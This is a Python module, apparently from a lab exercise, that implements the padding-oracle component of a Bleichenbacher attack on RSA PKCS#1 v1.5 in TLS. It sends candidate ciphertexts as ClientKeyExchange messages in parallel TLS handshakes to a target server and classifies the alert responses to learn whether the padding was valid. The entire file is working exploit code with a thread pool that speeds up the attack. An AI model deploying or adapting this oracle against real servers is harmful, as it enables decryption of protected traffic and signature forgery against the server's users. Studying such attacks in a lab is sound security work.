"""Oracle wrapper bridging the Bleichenbacher algorithm to the live server.

`bleichenbacher.attack` expects a callable `oracle(c) -> bool` taking the
candidate ciphertext as an integer. This module turns that into a
sequence of TLS handshakes against the lab nginx instance, where each
handshake sends the candidate ciphertext as the ClientKeyExchange and
classifies the server's alert response.

Each oracle query is a fully independent TLS handshake on its own
socket, so the queries parallelise cleanly. `batch` exposes that
parallelism via a thread pool — the attack's linear searches in steps
2a / 2b / 2c amortise their network round-trips over a configurable
number of concurrent connections.
"""

from __future__ import annotations

from concurrent.futures import ThreadPoolExecutor
from typing import List

from . import pkcs1, tls_client


class TLSOracle:
    """Padding oracle backed by the lab's vulnerable nginx server."""

    def __init__(self, host: str, port: int, modulus_byte_length: int, max_workers: int = 16):
        self._host = host
        self._port = port
        self._k = modulus_byte_length
        self._executor = ThreadPoolExecutor(max_workers=max_workers)
        self.queries = 0

    def __call__(self, c: int) -> bool:
        self.queries += 1
        ciphertext = pkcs1.i2osp(c, self._k)
        return tls_client.query_oracle(self._host, self._port, ciphertext).padding_was_valid

    def batch(self, cs: List[int]) -> List[bool]:
        """Submit a list of candidate ciphertexts in parallel; preserve order."""
        if not cs:
            return []
        self.queries += len(cs)
        cts = [pkcs1.i2osp(c, self._k) for c in cs]
        results = list(
            self._executor.map(
                lambda ct: tls_client.query_oracle(self._host, self._port, ct).padding_was_valid,
                cts,
            )
        )
        return results

    def close(self) -> None:
        self._executor.shutdown(wait=False, cancel_futures=True)
